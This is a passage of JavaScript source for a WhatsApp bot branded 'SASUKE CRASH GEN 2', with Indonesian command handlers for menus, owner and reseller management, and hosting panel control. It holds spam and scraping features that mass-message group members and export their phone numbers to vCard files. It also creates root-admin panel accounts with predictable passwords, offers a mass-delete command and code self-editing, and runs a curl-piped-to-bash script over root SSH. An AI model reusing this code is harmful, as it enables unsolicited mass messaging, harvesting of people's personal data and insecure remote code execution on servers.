            newsletterName: "CHANNEL SASUKE",
        }
    }
}, { quoted: { key: { participant: '0@s.whatsapp.net', remoteJid: "0@s.whatsapp.net" }, message: { conversation: "<>sasuke crash is here!!<>"}}})
}
break
case "newfitur": {
let newfitur = `
\`Fitur New\`
変 .play [eror]
変 .spotify [eror]
変 .mediafire 
変 .tiktok
変 .pushkontak
変 .listgc
変 .savekontak

\`Menu Panel\`
変 .1gb
変 .2gb
変 .3gb
変 .4gb
変 .5gb
変 .unli
変 .cadmin
変 .ptpanel
変 .ownerpanel
変 .listserver
変 .delserver
変 .deladmin
変 .listuser
変 .listadmin
変 .clearall [menghapus semua server]

\`Instal Panel\`
変 .installpanel
変 .createnode
変 .startwings

\`Group Menu\`
変 .kick
変 .hidetag

\`Group Menu\`
変 .jpmch

\`Digital Ocean\`
変 .sendvps
変 .cvps
変 .listdroplet 
変 .sisadroplet
変 .cekdroplet
変 .deldroplet

> NOTE : *jika bot ga ngerespon jangan di spam comand ler tunggu 1 menitan*
> *don't forget to follow all social media owners*
`
langgxyz.sendMessage(m?.chat, {
    document: fs.readFileSync("./lib/system/vocado.html"),
    jpegThumbnail: { url: "https://img101.pixhost.to/images/657/558933847_skyzopedia.jpg" },
    fileName: ucapanWaktu,
    fileLength: 13,
    pageCount: "404",
    mimetype: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
    caption: newfitur,
    contextInfo: {
        externalAdReply: {
            containsAutoReply: true,
            mediaType: 1,
            mediaUrl: '',
            renderLargerThumbnail: true,
            showAdAttribution: false,
            sourceUrl: "https://whatsapp.com/channel/0029VayJxDeChq6G8gMzsg1K",
            thumbnailUrl: "https://img101.pixhost.to/images/657/558933847_skyzopedia.jpg",
            title: "SASUKE CRASH GEN 2" ,
            body: "langgxyzxkingdanzi",
        },
        forwardingScore: 10,
        isForwarded: true,
        mentionedJid: [m?.sender],
        businessMessageForwardInfo: {
            businessOwnerJid: botNumber
        },
        forwardedNewsletterMessageInfo: {
            newsletterJid: '120363389358234218@newsletter',
            serverMessageId: null,
            newsletterName: "INFORMASI || SC SASUKE",
        }
    }
}, { quoted: { key: { participant: '0@s.whatsapp.net', remoteJid: "0@s.whatsapp.net" }, message: { conversation: "SASUKE CRAH GEN 2"}}});
}
break
case 'ownermenu': {
let ownermenu = `
\`Owner menu\`
変 .addseller
変 .listseller
変 .addowner
変 .delowner
変 .backup
変 .renamecase
変 .editcase
変 .clear
変 .getfunc
変 .tourl
変 .public/self
変 .enchard
変 .dana [khusus owner]
変 .gopay [khusus owner]
変 .ovo [khusus owner]
変 .qris [khusus owner]
`
langgxyz.sendMessage(m?.chat, {
    document: fs.readFileSync("./lib/system/vocado.html"),
    jpegThumbnail: { url: "https://img101.pixhost.to/images/657/558933847_skyzopedia.jpg" },
    fileName: ucapanWaktu,
    fileLength: 13,
    pageCount: "404",
    mimetype: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
    caption: ownermenu,
    contextInfo: {
        externalAdReply: {
            containsAutoReply: true,
            mediaType: 1,
            mediaUrl: '',
            renderLargerThumbnail: true,
            showAdAttribution: false,
            sourceUrl: "https://whatsapp.com/channel/0029VayJxDeChq6G8gMzsg1K",
            thumbnailUrl: "https://img101.pixhost.to/images/657/558933847_skyzopedia.jpg",
            title: "SASUKE CRASH GEN 2" ,
            body: "langgxyzxkingdanzi",
        },
        forwardingScore: 10,
        isForwarded: true,
        mentionedJid: [m?.sender],
        businessMessageForwardInfo: {
            businessOwnerJid: botNumber
        },
        forwardedNewsletterMessageInfo: {
            newsletterJid: '120363389358234218@newsletter',
            serverMessageId: null,
            newsletterName: "INFORMASI || SC SASUKE",
        }
    }
}, { quoted: { key: { participant: '0@s.whatsapp.net', remoteJid: "0@s.whatsapp.net" }, message: { conversation: "SASUKE CRAH GEN 2"}}});
}
break
case "public": {
if (!isOwner) return m.reply(mess.owner)
langgxyz.public = true
m.reply("Berhasil mengganti mode bot menjadi *Public*")
}
break
case "self": {
if (!isOwner) return m.reply(mess.owner)
langgxyz.public = false
m.reply("Berhasil mengganti mode bot menjadi *Self*")
}
break
case "addowner":
if (!isOwner) return m.reply(mess.owner)
if (!args[0]) return m.reply(`Penggunaan ${prefix+command} nomor\nContoh ${prefix+command} 6288905301692`)
bnnd = q.split("|")[0].replace(/[^0-9]/g, '')
let ceknye = await langgxyz.onWhatsApp(bnnd + `@s.whatsapp.net`)
if (ceknye.length == 0) return m.reply(`Masukkan Nomor Yang Valid Dan Terdaftar Di WhatsApp!!!`)
ownerNumber.push(bnnd)
fs.writeFileSync('./database/owner.json', JSON.stringify(ownerNumber))
m.reply(`Nomor ${bnnd} Telah Menjadi Owner!!!`)
break
        
case "delowner":
if (!isOwner) return m.reply(mess.owner)
if (!args[0]) return m.reply(`Penggunaan ${prefix+command} nomor\nContoh ${prefix+command} 6285702447728`)
ya = q.split("|")[0].replace(/[^0-9]/g, '')
unp = ownerNumber.indexOf(ya)
ownerNumber.splice(unp, 1)
fs.writeFileSync('./database/owner.json', JSON.stringify(ownerNumber))
m.reply(`Nomor ${ya} Telah Di Hapus Owner!!!`)
break
break
case "addseller": {
if (!isOwner) return m.reply(mess.owner)
if (!text && !m.quoted) return m.reply("contoh: 6285xxx")
const input = m.quoted ? m.quoted.sender : text.replace(/[^0-9]/g, "") + "@s.whatsapp.net"
const input2 = input.split("@")[0]
if (input2 === global.owner || premium.includes(input) || input === botNumber) return m.reply(`Nomor ${input2} sudah menjadi reseller!`)
premium.push(input)
await fs.writeFileSync("./database/premium.json", JSON.stringify(premium, null, 2))
m.reply(`Berhasil menambah reseller ✅`)
}
break

//================================================================================

case "listseller": {
if (premium.length < 1) return m.reply("Tidak ada user reseller")
let teks = `\n *[ ! ] List all reseller panel*\n`
for (let i of premium) {
teks += `\n* ${i.split("@")[0]}
* *Tag :* @${i.split("@")[0]}\n`
}
langgxyz.sendMessage(m.chat, {text: teks, mentions: premium}, {quoted: qloc1})
}
break

//================================================================================

case "delseller": {
if (!isOwner) return m.reply(mess.owner)
if (!m.quoted && !text) return m.reply("contoh: 6285xxxx")
const input = m.quoted ? m.quoted.sender : text.replace(/[^0-9]/g, "") + "@s.whatsapp.net"
const input2 = input.split("@")[0]
if (input2 == global.owner || input == botNumber) return m.reply(`Tidak bisa menghapus owner!`)
if (!premium.includes(input)) return m.reply(`Nomor ${input2} bukan reseller!`)
let posi = premium.indexOf(input)
await premium.splice(posi, 1)
await fs.writeFileSync("./library/database/premium.json", JSON.stringify(premium, null, 2))
m.reply(`Berhasil menghapus reseller ✅`)
}
break
case 'tourl': {
if (!isOwner) return m.reply(mess.owner)
                if (!m.quoted) return m.reply(`*Send/Reply the Video/Image Caption* ${prefix + command}`)
                let q = m.quoted ? m.quoted : m
                langgxyz.sendMessage(from, {
                    react: {
                        text: '⏱️',
                        key: m.key
                    }
                });
                let media = await q.download()
                let uploadImage = require('./lib/heltourl')
                let link = await uploadImage(media)
                m.reply(`Your Link : ${link}\nExpired Date : Liftime`)
            }
            break 
            case "pushkontak": {
if (!isOwner) return m.reply(mess.owner)
if (!text) return m.reply("*Contoh Command :*\n.pushkontak2 idgc|jeda|pesan\n\n*Note :* Jeda 1 detik = 1000\nketik *.listgc* untuk melihat semua list id grup")
if (!text.split("|")) return m.reply("*Contoh Command :*\n.pushkontak2 idgc|jeda|pesan\n\n*Note :* Jeda 1 detik = 1000\nketik *.listgc* untuk melihat semua list id grup")
var idnya = text.split("|")[0]
var delay = Number(text.split("|")[1])
var teks = text.split("|")[2]
if (!idnya.endsWith("@g.us")) return m.reply("Format ID Grup Tidak Valid")
if (isNaN(delay)) return m.reply("Format Delay Tidak Valid")
if (!teks) return m.reply("*Contoh Command :*\n.pushkontak2 idgc|jeda|pesan\n\n*Note :* Jeda 1 detik = 1000\nketik *.listgc* untuk melihat semua list id grup")
var groupMetadataa
try {
groupMetadataa = await langgxyz.groupMetadata(`${idnya}`)
} catch (e) {
return m.reply("*ID Grup* tidak valid!")
}
const participants = await groupMetadataa.participants
const halls = await participants.filter(v => v.id.endsWith('.net')).map(v => v.id)
m.reply(`Memproses Mengirim Pesan Ke *${halls.length}* Member Grup`)
for (let mem of halls) {
if (mem !== m.sender) {
contacts.push(mem)
await fs.writeFileSync('./database/contacts.json', JSON.stringify(contacts))
await langgxyz.sendMessage(mem, {text: teks}, {quoted: qloc2})
await sleep(Number(delay))
}}
try {
const uniqueContacts = [...new Set(contacts)]
const vcardContent = uniqueContacts.map((contact, index) => {
const vcard = [
"BEGIN:VCARD",
"VERSION:3.0",
`FN:BUYERLANGGXYZ[${createSerial(2)}] ${contact.split("@")[0]}`,
`TEL;type=CELL;type=VOICE;waid=${contact.split("@")[0]}:+${contact.split("@")[0]}`,
"END:VCARD",
"", ].join("\n")
return vcard }).join("")
fs.writeFileSync("./database/contacts.vcf", vcardContent, "utf8")
} catch (err) {
m.reply(err.toString())
} finally {
if (m.chat !== m.sender) await m.reply(`Berhasil Mengirim Pesan Ke *${halls.length} Member Grup*, File Contact Berhasil Dikirim ke Private Chat`)
await langgxyz.sendMessage(m.sender, { document: fs.readFileSync("./database/contacts.vcf"), fileName: "contacts.vcf", caption: "File Contact Berhasil Di Buat✅", mimetype: "text/vcard", }, { quoted: m })
contacts.splice(0, contacts.length)
await fs.writeFileSync("./database/contacts.json", JSON.stringify(contacts))
await fs.writeFileSync("./database/contacts.vcf", "")
}}
break
        case "listgc": case "cekid": case"listgrup": {

let gcall = Object.values(await langgxyz.groupFetchAllParticipating().catch(_=> null))

let listgc = `*｢ LIST ALL CHAT GRUP ｣*\n\n`

await gcall.forEach((u, i) => {

listgc += `*• Nama :* ${u.subject}\n*• ID :* ${u.id}\n*• Total Member :* ${u.participants.length} Member\n*• Status Grup :* ${u.announce == true ? "Tertutup" : "Terbuka"}\n*• Pembuat :* ${u.owner ? u.owner.split('@')[0] : 'Sudah keluar'}\n\n`

})

m.reply(listgc)

}
break
case 'jpmch': {
    if (!isOwner) return m.reply(mess.owner);
    if (!text) return m.reply("masukkan teks untuk dikirim!"); // Periksa apakah teks tersedia

    try {
        // Ambil daftar ID saluran secara otomatis dari fungsi atau API
        const daftarSaluran = await getAllChannels(); // Fungsi untuk mendapatkan semua ID saluran

        if (daftarSaluran.length === 0) return m.reply("Tidak ada saluran yang ditemukan!");

        // Kirim pesan ke semua saluran yang ditemukan
        for (const idSaluran of daftarSaluran) {
            try {
                await langgxyz.sendMessage(idSaluran, { text: text }); // Kirim pesan
                console.log(`Pesan berhasil dikirim ke saluran: ${idSaluran}`);
            } catch (error) {
                console.error(`Gagal mengirim ke saluran ${idSaluran}:`, error.message);
            }
        }

        m.reply("Berhasil mengirim pesan ke semua saluran WhatsApp!");
    } catch (error) {
        console.error("Terjadi kesalahan saat mengambil daftar saluran:", error.message);
        m.reply("Gagal mengambil daftar saluran. Pastikan sistem sudah benar!");
    }
}
break
case "cekidch": case "idch": {
    if (!text) return m.reply("mana linkchnya?")
    if (!text.includes("https://whatsapp.com/channel/")) return m.reply("Link tautan tidak valid")
    let result = text.split('https://whatsapp.com/channel/')[1]
    try {
        let res = await langgxyz.newsletterMetadata("invite", result)
        if (!res) return m.reply("Gagal mengambil metadata")
        let teks = `
*ID :* ${res.id}
*Nama :* ${res.name}
*Total Pengikut :* ${res.subscribers}
*Status :* ${res.state}
*Verified :* ${res.verification == "VERIFIED" ? "Terverifikasi" : "Tidak"}
        `
        return m.reply(teks)
    } catch (error) {
        console.error(error);
        return m.reply("Terjadi kesalahan saat mengambil metadata");
    }
}
break;
case 'decrypt':
    if (!isPrem) return m.reply(mess.premium);
    if (!text) return m.reply('Mana textnya');
    const memek = await deobfuscate(text);
    const water = `/*\n * Deobfuscated By Erlangga\n * Buy Script Pv me\n*/\n\n`;
    const lastt = water + memek; 
    await langgxyz.sendMessage(m.chat, { 
        document: Buffer.from(lastt, 'utf-8'), 
        fileName: 'deobfuscated_code.js', 
        mimetype: 'application/javascript' 
    }, { quoted: m, caption: 'Sukses Deobfuscation' });

    break;
case 'enc':
    if (!isPrem) return m.reply(mess.premium)
    if (!text) return m.reply('Mana textnya');

    // Proses deobfuscation
    const kkkk = await EncryptJs(text);

    // Pastikan hasilDeobfuscate adalah string dan hapus tanda kutip di awal dan akhir
    const cleanResult = kkkk.replace(/^"|"$/g, ''); // Menghapus tanda kutip di awal dan akhir

    // Tambahkan watermark di awal hasil
    const watermark = `/*\n * Obfuscated By Erlangga\n * Buy Script Pv me\n\n*/\n\n`;
    const finalResult = watermark + cleanResult; // Gabungkan watermark dengan hasil asli

    // Mengirim hasil sebagai file JavaScript
    await langgxyz.sendMessage(m.chat, { 
        document: Buffer.from(finalResult, 'utf-8'), 
        fileName: 'obfuscated_code.js', // Nama file yang akan dikirim
        mimetype: 'application/javascript' // MIME type untuk JavaScript
    }, { quoted: m, caption: 'Suksess' });

    break;
case 'mediafire': {
    async function mediafiredll(url) {
        const res = await axios.get(`https://www-mediafire-com.translate.goog/${url.replace('https://www.mediafire.com/', '')}?_x_tr_sl=en&_x_tr_tl=fr&_x_tr_hl=en&_x_tr_pto=wapp`);
        const $ = cheerio.load(res.data);
        
        const fileurl = $('#downloadButton').attr('href');
        const filename = $('body > main > div.content > div.center > div > div.dl-btn-cont > div.dl-btn-labelWrap > div.promoDownloadName.notranslate > div')
            .attr('title')
            .replaceAll(' ', '')
            .replaceAll('\n', '');
        
        const date = $('body > main > div.content > div.center > div > div.dl-info > ul > li:nth-child(2) > span').text();
        const filesize = $('#downloadButton').text()
            .replace('Download', '')
            .replace('(', '')
            .replace(')', '')
            .replace('\n', '')
            .replace('\n', '')
            .replace('                         ', '')
            .replaceAll(' ', '');
        
        let filetype = '';
        let rese = await axios.head(fileurl);
        filetype = rese.headers['content-type'];

        return { filename, filesize, date, filetype, fileurl };
    }

    let input = `*Example*: ${prefix + command} https://www.mediafire.com/xxxxxxx*`;
    
    if (!text) return m.reply(input);
    
    const dataJson = await mediafiredll(text);
    const { filename, filesize, date, filetype, fileurl } = dataJson
    if (filesize.split('MB')[0] >= 100) {
        return m.reply('*size nya gede banget kocak, ogah ah*');
    }

    await sleep(500);
    
    const caption = `≡ *MEDIAFIRE*

▢ *Name* : ${filename}
▢ *Size* : ${filesize}
▢ *Type* : ${filetype}
▢ *UploadAt*: ${date}`;

     langgxyz.sendMessage(m.chat, { document : { url : fileurl}, fileName : filename, caption: caption, mimetype: filetype }, { quoted : qloc1 });
}
break;
case 'renamecase':
    if (!q) return m.reply('Format tidak valid. Contoh: renamecase izintes|izintesnew');
    if (!isOwner) return m.reply(mess.owner);

    // Pisahkan input menjadi nama case lama dan nama case baru
    const [oldCaseName, newCaseName] = q.split('|').map(name => name.trim());

    if (!oldCaseName || !newCaseName) {
        return m.reply('Format tidak valid. Contoh: renamecase izintes|izintesnew');
    }

    // Path ke file yang berisi switch-case
    const rinembos = path.join(__dirname, 'langgxyz.js');

    try {
        // Baca file secara sinkron
        let data = fs.readFileSync(rinembos, 'utf8');

        // Ekspresi reguler untuk mencari case berdasarkan nama lama
        const caseRegex = new RegExp(`case\\s+'${oldCaseName}'\\s*:\\s*`, 'g');
        const startIndex = data.search(caseRegex);

        if (startIndex === -1) {
            return m.reply(`Case '${oldCaseName}' tidak ditemukan.`);
        }

        // Cari case berikutnya setelah case yang dicari
        const nextCasePattern = /case\s+'/g;
        nextCasePattern.lastIndex = startIndex + 1;
        const nextCaseMatch = nextCasePattern.exec(data);

        // Update nama case
        const updatedData = data.replace(caseRegex, `case '${newCaseName}':`);
        
        // Tulis kembali ke file
        fs.writeFileSync(rinembos, updatedData, 'utf8');
        m.reply(`Case '${oldCaseName}' sukses menjadi '${newCaseName}'!`);
    } catch (err) {
        console.error(err);
        m.reply('Terjadi kesalahan saat membaca atau menulis file.');
    }
    break;
    case 'editcase':
    if (!q) return m.reply('Mana case yang ingin diedit? Format: .editcase case \'namafitur\':\n\n<kode baru>');
    if (!isOwner) return m.reply(mess.owner);

    const caseNameRegex = /case\s+'([^']+)':/; 
    const match = q.match(caseNameRegex);

    if (!match) {
        return m.reply('Format tidak benar. Contoh: .editcase case \'namafitur\':\n\n<kode baru>');
    }

    const caseName = match[1]; 
    const newCode = q.replace(caseNameRegex, '').trim(); 

   
    const filenyabang = path.join(__dirname, 'langgxyz.js');

    try {
        
        let data = fs.readFileSync(filenyabang, 'utf8');
        const caseRegex = new RegExp(`case\\s+'${caseName}'\\s*:\\s*`, 'g');
        const startIndex = data.search(caseRegex);

        if (startIndex !== -1) {
            let endIndex = -1;
            const breakPattern = /break\s*;/g;
            breakPattern.lastIndex = startIndex;
            const breakMatch = breakPattern.exec(data);

            if (breakMatch) {
                endIndex = breakMatch.index + breakMatch[0].length;
            }

           
            const nextCasePattern = /case\s+'/g;
            nextCasePattern.lastIndex = startIndex + 1;
            const nextCaseMatch = nextCasePattern.exec(data);

            if (nextCaseMatch && (endIndex === -1 || nextCaseMatch.index < endIndex)) {
                endIndex = nextCaseMatch.index;
            }

            if (endIndex !== -1) {
                const updatedCode = `case '${caseName}':\n${newCode}\n`;
                data = data.slice(0, startIndex) + updatedCode + data.slice(endIndex);
                fs.writeFileSync(filenyabang, data, 'utf8');
                m.reply(`Succesfully update case ${q}!`);
            } else {
                m.reply('Maaf, tidak ditemukan akhir yang jelas untuk case tersebut.');
            }
        } else {
            m.reply('Sorry, case nya gada di file langgxyz.js');
        }
    } catch (err) {
        console.error(err);
        m.reply('Eror, silahkan cek console untuk lihat apa yang eror');
    }
    break;
case "savekontak": {
if (!isOwner) return m.reply(mess.owner)
if (!text) return m.reply("mana idgrupnya?")
let res = await langgxyz.groupMetadata(text)
const halls = await res.participants.filter(v => v.id.endsWith('.net')).map(v => v.id)
for (let mem of halls) {
if (mem !== botNumber && mem.split("@")[0] !== global.owner) {
contacts.push(mem)
fs.writeFileSync('./database/contacts.json', JSON.stringify(contacts))
}}
try {
const uniqueContacts = [...new Set(contacts)]
const vcardContent = uniqueContacts.map((contact, index) => {
const vcard = [
"BEGIN:VCARD",
"VERSION:3.0",
`FN:Buyer Langgxyz - ${contact.split("@")[0]}`,
`TEL;type=CELL;type=VOICE;waid=${contact.split("@")[0]}:+${contact.split("@")[0]}`,
"END:VCARD",
"", ].join("\n")
return vcard }).join("")
fs.writeFileSync("./database/contacts.vcf", vcardContent, "utf8")
} catch (err) {
m.reply(err.toString())
} finally {
if (m.chat !== m.sender) await m.reply(`*Berhasil membuat file kontak ✅*
File kontak telah dikirim ke private chat
Total *${halls.length}* kontak`)
await langgxyz.sendMessage(m.sender, { document: fs.readFileSync("./database/contacts.vcf"), fileName: "contacts.vcf", caption: `File kontak berhasil dibuat ✅\nTotal *${halls.length}* kontak`, mimetype: "text/vcard", }, { quoted: m })
contacts.splice(0, contacts.length)
await fs.writeFileSync("./database/contacts.json", JSON.stringify(contacts))
await fs.writeFileSync("./database/contacts.vcf", "")
}}
break
           case 'cadmin': {
if (!isOwner) return m.reply(mess.owner)
let s = q.split(',')
let email = s[0];
let username = s[0]
let nomor = s[1]
if (s.length < 2) return m.reply(`*Format salah!*
Penggunaan:
${prefix + command} user,nomer`)
if (!username) return m.reply(`Ex : ${prefix+command} Username,@tag/nomor\n\nContoh :\n${prefix+command} example,@user`)
if (!nomor) return m.reply(`Ex : ${prefix+command} Username,@tag/nomor\n\nContoh :\n${prefix+command} example,@user`)
let password = username + "Langgdevv"
let nomornya = nomor.replace(/[^0-9]/g, '')+'@s.whatsapp.net'
let f = await fetch(domain + "/api/application/users", {
"method": "POST",
"headers": {
"Accept": "application/json",
"Content-Type": "application/json",
"Authorization": "Bearer " + apikey
},
"body": JSON.stringify({
"email": username + "@gmail.com",
"username": username,
"first_name": username,
"last_name": "Memb",
"language": "en",
 "root_admin" : true,  
"password": password.toString()
})

})

let data = await f.json();

if (data.errors) return m.reply(JSON.stringify(data.errors[0], null, 2));

let user = data.attributes

let tks = `
TYPE: user

📡ID: ${user.id}
🌷UUID: ${user.uuid}
👤USERNAME: ${user.username}
📬EMAIL: ${user.email}
🦖NAME: ${user.first_name} ${user.last_name}
🔥LANGUAGE: ${user.language}
📊ADMIN: ${user.root_admin}
☢️CREATED AT: ${user.created_at}`
    const listMessage = {

        text: tks,

    }

	

    await langgxyz.sendMessage(m.chat, listMessage)

    await langgxyz.sendMessage(nomornya, {

        text: `*BERIKUT DETAIL AKUN ADMIN  PANEL ANDA*\n

👤USERNAME :  ${username}
🔑PASSWORD: ${password}
🌐LOGIN: ${domain}

*NOTE : OWNER HANYA MENGIRIM 1X DATA AKUN ANDA MOHON DI SIMPAN BAIK BAIK KALAU DATA AKUN ANDA HILANG OWNER TIDAK DAPAT MENGIRIM AKUN ANDA LAGI*
*NOTE2 : ADMIN PANEL DI LARANG OPEN ADMIN PANEL LAGI, KETAUAN OPEN ADMIN PANEL OTW BLACKLIST DRI GB NO DRAMA NO REFF MAU OPEN ADMIN PANEL LAGI? UP KE PT PANEL/OWNER PANEL, ADMIN PANEL HANYA BOLEH OPEN RESELLER PANEL SELAIN ITU DI LARANG KERAS*
© Erlangga
`,

    })

} 
break
case "ptpanel": {
if (!isOwner) return m.reply(`*MAU NGAPAIN COBA ANAK YAPITT INI*`)
if (!isOwner) return m.reply(mess.owner)

let s = q.split(',')
let email = s[0];
let username = s[0]
let nomor = s[1]
if (s.length < 2) return m.reply(`*Format salah!*
Penggunaan:
${prefix + command} user,nomer`)
if (!username) return m.reply(`Ex : ${prefix+command} Username,@tag/nomor\n\nContoh :\n${prefix+command} example,@user`)
if (!nomor) return m.reply(`Ex : ${prefix+command} Username,@tag/nomor\n\nContoh :\n${prefix+command} example,@user`)
let password = username + "024"
let nomornya = nomor.replace(/[^0-9]/g, '')+'@s.whatsapp.net'
let f = await fetch(domain + "/api/application/users", {
"method": "POST",
"headers": {
"Accept": "application/json",
"Content-Type": "application/json",
"Authorization": "Bearer " + apikey
},
"body": JSON.stringify({
"email": username + "@gmail.com",
"username": username,
"first_name": username,
"last_name": "Memb",
"language": "en",
 "root_admin" : true,  
"password": password.toString()
})

})

let data = await f.json();

if (data.errors) return m.reply(JSON.stringify(data.errors[0], null, 2));

let user = data.attributes

let tks = `
TYPE: USER

ID: ${user.id}
USERNAME: ${user.username}
EMAIL: ${user.email}
NAME: ${user.first_name} ${user.last_name}
CREATED AT: ${user.created_at}
`
    const listMessage = {

        text: tks,

    }

	

    await langgxyz.sendMessage(m.chat, listMessage)

    await langgxyz.sendMessage(nomornya, {

        text: `_*BERIKUT DETAIL AKUN PT PANEL ANDA*_\n

Username :  ${username}
Password: ${password}
Login: ${domain}

_*NOTE :*_
_*OWNER HANYA MENGIRIM 1X DATA AKUN ANDA MOHON DI SIMPAN BAIK BAIK KALAU DATA AKUN ANDA HILANG OWNER TIDAK DAPAT MENGIRIM AKUN ANDA LAGI*_
`,

    })        
}
break
case "ownerpanel": {
if (!isOwner) return m.reply(`*MAU NGAPAIN COBA ANAK YAPITT INI*`)
if (!isOwner) return m.reply(mess.owner)

let s = q.split(',')
let email = s[0];
let username = s[0]
let nomor = s[1]
if (s.length < 2) return m.reply(`*Format salah!*
Penggunaan:
${prefix + command} user,nomer`)
if (!username) return m.reply(`Ex : ${prefix+command} Username,@tag/nomor\n\nContoh :\n${prefix+command} example,@user`)
if (!nomor) return m.reply(`Ex : ${prefix+command} Username,@tag/nomor\n\nContoh :\n${prefix+command} example,@user`)
let password = username + "024"
let nomornya = nomor.replace(/[^0-9]/g, '')+'@s.whatsapp.net'
let f = await fetch(domain + "/api/application/users", {
"method": "POST",
"headers": {
"Accept": "application/json",
"Content-Type": "application/json",
"Authorization": "Bearer " + apikey
},
"body": JSON.stringify({
"email": username + "@gmail.com",
"username": username,
"first_name": username,
"last_name": "Memb",
"language": "en",
 "root_admin" : true,  
"password": password.toString()
})

})

let data = await f.json();

if (data.errors) return m.reply(JSON.stringify(data.errors[0], null, 2));

let user = data.attributes

let tks = `
TYPE: USER

ID: ${user.id}
USERNAME: ${user.username}
EMAIL: ${user.email}
NAME: ${user.first_name} ${user.last_name}
CREATED AT: ${user.created_at}
`
    const listMessage = {

        text: tks,

    }

	

    await langgxyz.sendMessage(m.chat, listMessage)

    await langgxyz.sendMessage(nomornya, {

        text: `_*BERIKUT DETAIL AKUN OWNER PANEL ANDA*_\n

Username :  ${username}
Password: ${password}
Login: ${domain}

_*NOTE :*_
_OWNER HANYA MENGIRIM 1X DATA AKUN ANDA MOHON DI SIMPAN BAIK BAIK KALAU DATA AKUN ANDA HILANG OWNER TIDAK DAPAT MENGIRIM AKUN ANDA LAGI_
`,

    })        
}
break
case "listserver": {
  if (!isOwner) return m.reply(mess.owner);
  let page = args[0] ? args[0] : '1';
  let f = await fetch(domain + "/api/application/servers?page=" + page, {
    "method": "GET",
    "headers": {
      "Accept": "application/json",
      "Content-Type": "application/json",
      "Authorization": "Bearer " + apikey
    }
  });
  let res = await f.json();
  let servers = res.data;
  let sections = [];
  let messageText = "Berikut adalah daftar server Lu:\n\n";
  
  for (let server of servers) {
    let s = server.attributes;
    
    let f3 = await fetch(domain + "/api/client/servers/" + s.uuid.split`-`[0] + "/resources", {
      "method": "GET",
      "headers": {
        "Accept": "application/json",
        "Content-Type": "application/json",
        "Authorization": "Bearer " + capikey
      }
    });
    
    let data = await f3.json();
    let status = data.attributes ? data.attributes.current_state : s.status;
    
    messageText += `ID Server: ${s.id}\n`;
    messageText += `Nama Server: ${s.name}\n`;
    messageText += `Status: ${status}\n\n`;
  }
  
  messageText += `Halaman: ${res.meta.pagination.current_page}/${res.meta.pagination.total_pages}\n`;
  messageText += `Total Server: ${res.meta.pagination.count}`;
  
  await langgxyz.sendMessage(m.chat, { text: messageText }, { quoted: qloc1 });
  
  if (res.meta.pagination.current_page < res.meta.pagination.total_pages) {
    m.reply(`Gunakan perintah ${prefix}listsrv ${res.meta.pagination.current_page + 1} untuk melihat halaman selanjutnya.`);
  }        
}
break;
case 'clearall': {
 if (!isOwner) return m.reply(mess.owner);

 try {
 // Ambil semua server
 let serverFetch = await fetch(domain + "/api/application/servers", {
 method: "GET",
 headers: {
 "Accept": "application/json",
 "Content-Type": "application/json",
 "Authorization": "Bearer " + apikey,
 }
 });

 let serverRes = await serverFetch.json();
 let servers = serverRes.data;

 if (!servers || servers.length === 0) {
 m.reply('Tidak ada server yang ditemukan.');
 } else {
 // Loop melalui setiap server dan menghapusnya
 for (let server of servers) {
 let s = server.attributes;

 let deleteServer = await fetch(domain + "/api/application/servers/" + s.id, {
 method: "DELETE",
 headers: {
 "Accept": "application/json",
 "Content-Type": "application/json",
 "Authorization": "Bearer " + apikey,
 }
 });

 if (deleteServer.ok) {
 m.reply(`*Berhasil menghapus server dengan ID: ${s.id}*`);
 } else {
 let errorText = await deleteServer.text();
 langgxyz(`Gagal menghapus server dengan ID: ${s.id}. Error: ${deleteServer.status} - ${errorText}`);
 }
 }
 langgxyz('*Semua server berhasil dihapus!*');
 }

 // Ambil semua user
 let userFetch = await fetch(domain + "/api/application/users", {
 method: "GET",
 headers: {
 "Accept": "application/json",
 "Content-Type": "application/json",
 "Authorization": "Bearer " + apikey,
 }
 });

 let userRes = await userFetch.json();
 let users = userRes.data;

 if (!users || users.length === 0) {
 m.reply('Tidak ada user yang ditemukan.');
 } else {
 // Loop melalui setiap user dan hapus jika bukan admin
 for (let user of users) {
 let u = user.attributes;

 if (!u.root_admin) {
 let deleteUser = await fetch(domain + "/api/application/users/" + u.id, {
 method: "DELETE",
 headers: {
 "Accept": "application/json",
 "Content-Type": "application/json",
 "Authorization": "Bearer " + apikey,
 }
 });

 if (deleteUser.ok) {
 m.reply(`*Berhasil menghapus user dengan ID: ${u.id}*`);
 } else {
 let errorText = await deleteUser.text();
 langgxyz(`Gagal menghapus user dengan ID: ${u.id}. Error: ${deleteUser.status} - ${errorText}`);
 }
 }
 }
 m.reply('*Semua user kecuali admin berhasil dihapus!*');
 }
 
 } catch (error) {
 return m.reply('Terjadi kesalahan: ' + error.message);
 }
}
break;
case "uninstallpanel": {
    if (!isOwner) return m.reply(mess.owner);
    if (!text || !text.includes("|")) return m.reply("Format salah! Contoh: ipvps|pwvps");

    var vpsnya = text.split("|");
    if (vpsnya.length < 2) return m.reply("Format salah! Contoh: ipvps|pwvps");
    
    let ipvps = vpsnya[0].trim();
    let passwd = vpsnya[1].trim();

    const connSettings = {
        host: ipvps,
        port: '22',
        username: 'root',
        password: passwd
    };

    const uninstallCommand = `bash <(curl -s https://pterodactyl-installer.se)`;
    const boostmysqlCommand = "\n"; // Jika ada perintah tambahan, tambahkan di sini
    const sshClient = new Client();

    sshClient.on('ready', async () => {
        await m.reply("Memproses *uninstall* server panel...\nTunggu 1-10 menit hingga proses selesai.");

        sshClient.exec(uninstallCommand, (err, stream) => {
            if (err) return m.reply("Terjadi kesalahan saat menjalankan perintah uninstall.");

            stream.on('close', () => {
                sshClient.exec(boostmysqlCommand, (err, stream) => {
                    if (err) return m.reply("Terjadi kesalahan saat menjalankan perintah tambahan.");

                    stream.on('close', () => {
                        m.reply("Berhasil *uninstall* server panel ✅");
                        sshClient.end();
                    }).on('data', (data) => {
                        console.log(data.toString());
                        if (data.toString().includes("Remove all MariaDB databases? [yes/no]")) {
                            stream.write("yes\n");
                        }
                    }).stderr.on('data', (data) => {
                        console.error(data.toString());
                    });
                });
            }).on('data', (data) => {
                console.log(data.toString());
                if (data.toString().includes("Input 0-6")) {
                    stream.write("6\n");
                }
                if (data.toString().includes("(y/N)")) {
                    stream.write("y\n");
                }
                if (data.toString().includes("Choose the panel user (to skip don't input anything):")) {
                    stream.write("\n");
                }
                if (data.toString().includes("Choose the panel database (to skip don't input anything):")) {
                    stream.write("\n");
                }
            }).stderr.on('data', (data) => {
                console.error(data.toString());
            });
